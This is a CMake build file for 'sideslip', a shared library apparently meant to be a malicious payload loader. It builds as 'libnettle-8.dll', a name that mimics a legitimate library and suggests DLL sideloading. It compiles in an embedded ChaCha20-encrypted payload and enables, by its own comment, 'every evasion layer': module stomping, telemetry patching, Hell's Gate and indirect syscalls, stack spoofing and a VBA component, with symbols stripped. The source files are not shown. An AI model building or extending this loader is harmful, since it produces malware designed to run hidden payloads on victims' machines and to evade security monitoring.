cmake_minimum_required(VERSION 3.13)
project(sideslip C)

enable_language(ASM)

# The build IS the validated configuration: every evasion layer compiled in,
# preflight action LOG (0), thread launch backend (0), ASLR on. There are no
# build toggles; changing any of this means editing these lines.
add_compile_definitions(
    stomp=1
    telemetry=1
    indirect=1
    stackspoof=1
    preflight=1
    preflight_action=0
    launch=1
    launch_mode=0
    vba=1
)

option(debug_trace "compile loader tracing" OFF)
if(debug_trace)
    add_compile_definitions(dbg_on=1)
endif()

if(NOT DEFINED output_name)
    set(output_name "libnettle-8")
endif()

add_library(sideslip SHARED sideslip.c payload_embed.c chacha20.c puff.c hells_gate.c stomp.c telemetry.c syscalls.S apt/indirect.c apt/preflight.c apt/vba.c apt/launch.c apt/spoof.c apt/spoof.S)
set_target_properties(sideslip PROPERTIES
    OUTPUT_NAME "${output_name}"
    PREFIX ""
    SUFFIX ".dll"
)

target_compile_options(sideslip PRIVATE
    -O2
    -fPIE
    -fno-ident
    -fno-asynchronous-unwind-tables -fno-unwind-tables
    -fno-stack-protector -fno-builtin -fno-tree-loop-distribute-patterns
    -ffunction-sections -fdata-sections
    -fno-exceptions
    -Wall -Wextra -Wno-unused-parameter -Wno-unused-function
)

target_link_options(sideslip PRIVATE
    -shared
    -Wl,--nxcompat
    -Wl,--dynamicbase
    -Wl,--high-entropy-va
    -Wl,--exclude-all-symbols
    -Wl,-s
)

target_link_libraries(sideslip PRIVATE kernel32 msvcrt)
